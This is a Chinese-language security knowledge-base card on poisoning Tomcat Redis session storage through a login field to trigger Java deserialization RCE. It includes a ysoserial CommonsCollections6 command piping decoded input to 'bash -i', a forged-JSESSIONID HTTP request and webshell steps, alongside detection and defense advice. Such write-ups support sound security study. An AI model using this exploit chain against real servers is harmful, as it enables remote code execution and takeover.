---
id: web-java-deser-tomcat-redis-session-manager-app-poisoning
title: Tomcat Redis Session Manager 会话反序列化：借应用把序列化 payload 写入 Redis 会话值，伪造 JSESSIONID 触发 CC 链 RCE
type: scenario
domain: web
path: web/java/deserialization
technique: tomcat-redis-session-manager-deserialize-app-poisoning
tags:
- java
- deserialization
- tomcat
- redis
- session
- ysoserial
- commons-collections
- rce
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1169
  verified_at: '2026-12-13T16:15:25+08:00'
  notes: 已对照原文与图4-13核对：硬编码登录/失败登录仍写会话、serialize 后 base64 存 Redis、deserializeSessionData 反序列化、lib 中 tomcat-cluster-redis-session-manager-4.0 与 commons-collections-3.1、CC6 payload 作 password、JSESSIONID=fail::hacker 触发、蚁剑与 etccc/f.lag 均一致；已将PoC文件名去题名化并保留JSESSIONID映射未解释的说明（confidence medium）；--force 与既有 shiro-redis 需Redis口令卡机制不同，成立；未填versions（版本仅为测试环境lib）。未验证点：未按fail::hacker映射复跑。
url: /docs/web/java/deserialization/web-java-deser-tomcat-redis-session-manager-app-poisoning/
draft: false
kb_aliases:
- tomcat-cluster-redis-session-manager 反序列化
- deserializeSessionData
- Redis 会话投毒
- JSESSIONID 触发反序列化
- 无 Redis 权限会话投毒
---

## 一句话结论

当应用使用 tomcat-cluster-redis-session-manager 把会话以（base64 编码的）Java 序列化数据存进 Redis，并且登录等流程会把用户可控字段写入会话（失败登录也写）时，攻击者无需任何 Redis 权限：把 ysoserial 生成的 CommonsCollections 链序列化数据作为登录字段提交，让它随会话写入 Redis，再用对应 JSESSIONID 请求应用，session manager 读回会话时 `deserializeSessionData` 直接反序列化该数据，触发 RCE（原文用 CC6 写 JSP webshell 后工具直连）。

## 原理

- **会话持久化即反序列化入口**：tomcat-cluster-redis-session-manager（原文 lib 中为 4.0 版，配 jedis）负责把 Tomcat 会话持久化到 Redis；加载会话时调用 `Serializer.deserializeSessionData(data, newSession, metadata)`，对 Redis 里的值做 Java 反序列化。原文源码截图可见 `metadata = new SessionMetadata(); Session newSession = createEmptySession(); this.serializer.deserializeSessionData(data, newSession, metadata);`。
- **应用把可控数据写进会话**：登录流程把登录信息缓存到 Redis（base64 编码），且失败登录路径同样执行写入。攻击者提交的"口令"因此会进入会话存储——这提供了不接触 Redis 的写入通道。
- **投毒为序列化流**：把 ysoserial 生成的 CommonsCollections6 序列化字节做 base64 后作为口令提交；应用将其写入会话存储，Redis 值即为可被 session manager 读回反序列化的字节流。classpath 中存在 commons-collections 3.1，CC6 在"高版本 JRE"下仍可用。
- **触发**：携带对应 JSESSIONID 重新请求，session manager 按会话 id 从 Redis 取回被投毒的值并反序列化，`readObject` 过程触发 gadget 链执行（原文为写 JSP webshell，随后蚁剑连接、在异常目录读到目标文件）。
- **为什么成立**：会话存储层信任 Redis 中的值，反序列化前没有类型白名单/完整性校验；应用层又允许把攻击者输入写入会话值，两者叠加把"会话持久化"变成反序列化 RCE 通道。
- 说明：原文未解释最后一步 JSESSIONID（示例为 `fail::hacker`）与投毒会话键的精确映射；复现时需按目标 session key/id 格式对齐，核心链路以原文截图为准。

## 触发条件

- 目标使用 tomcat-cluster-redis-session-manager 或同类把会话以 Java 原生序列化存 Redis 的组件，Redis 中的值被反序列化读取。
- 应用在登录等流程把用户可控数据写入会话（含失败路径），且写入前不做内容校验。
- classpath 存在可用的反序列化 gadget（原文 commons-collections 3.1 → CC6），JRE 适配所选链。
- 攻击者能构造/命中存放 payload 的会话键并控制 JSESSIONID。

## 利用步骤

1. 识别组件：应用 lib 中存在 tomcat-cluster-redis-session-manager、jedis、commons-collections 3.1；源码显示登录信息（即使失败）会以 base64 形式缓存进 Redis；会话读取路径调用 `deserializeSessionData`。
2. 用 ysoserial 生成 CommonsCollections6 payload，命令包装成可写 JSP webshell 的 base64 bash 形式（`bash -c {echo,<base64>}|{base64,-d}|{bash,-i}`）。
3. 将生成的 `.ser` 内容做一次 base64 编码，作为登录请求的 password 字段提交；登录失败无妨，序列化数据已写入 Redis 会话。
4. 重发请求并把 JSESSIONID 改为指向该会话的键（原文示例 `fail::hacker`），触发会话加载与反序列化。
5. 反序列化执行命令，落地 JSP webshell；用管理工具连接该 webshell 继续操作。

## PoC

```bash
# 1) 生成 CC6 序列化 payload（命令按需替换为写 webshell / 反弹 shell）
java -jar ysoserial.jar CommonsCollections6 \
  "bash -c {echo,<写入shell.jsp的base64>}|{base64,-d}|{bash,-i}" > payload.ser

# 2) 外层 base64（Redis 会话值本身按 base64 存储）
python -c "import base64;print(base64.b64encode(open('payload.ser','rb').read()).decode())"
```

```http
POST /main.jsp HTTP/1.1
Host: target:8080
Content-Type: application/x-www-form-urlencoded
Cookie: JSESSIONID=<session-id>

username=hacker&password=<步骤2的base64串>
```

```text
随后重发请求并改为：
Cookie: JSESSIONID=<指向投毒会话的键，原文示例 fail::hacker>
→ session manager 读回并反序列化，命令执行
```

说明：原文用上述流程完成 RCE 并以工具直连 webshell；PoC 为结构化整理，未在本机执行。JSESSIONID 与投毒会话键的映射需按目标实现调整。

## 变体与关联

- 关联：[[web-java-deser-shiro-redis-cache-session-deserialization]]（同为 Redis 会话/缓存值反序列化 sink；那张卡需要先拿到 Redis 口令直接写 `shiro:session`，本卡是借应用登录写入口投毒，无需 Redis 访问）。
- 变体：会话持久化组件可换成其他把 Java 序列化数据存 Redis 的实现（自研 session DAO、Spring Session Redis 的 JDK 序列化模式等），只要应用能把可控字节写进会话值。
- 边界：会话值加密/签名、反序列化加 ObjectInputFilter 白名单、会话写入前做类型/内容过滤、或无法命中投毒会话键时，该链不成立。

## 检测与防御

- 检测：Redis 会话值中出现 Java 序列化魔数（`rO0AB` base64 头）或异常 gadget 类名；登录字段出现超长 base64；携带不存在/异常格式 JSESSIONID 却触发反序列化或会话加载；会话反序列化异常日志。
- 防御：会话存储使用带签名的加密序列化格式，禁用裸 JDK 序列化；反序列化配置 ObjectInputFilter 白名单（仅允许应用会话类）；不要把登录凭据等用户输入写入会话，失败登录不落会话；限制 Redis 访问与会话 id 可预测性；升级组件并对会话值做完整性校验。
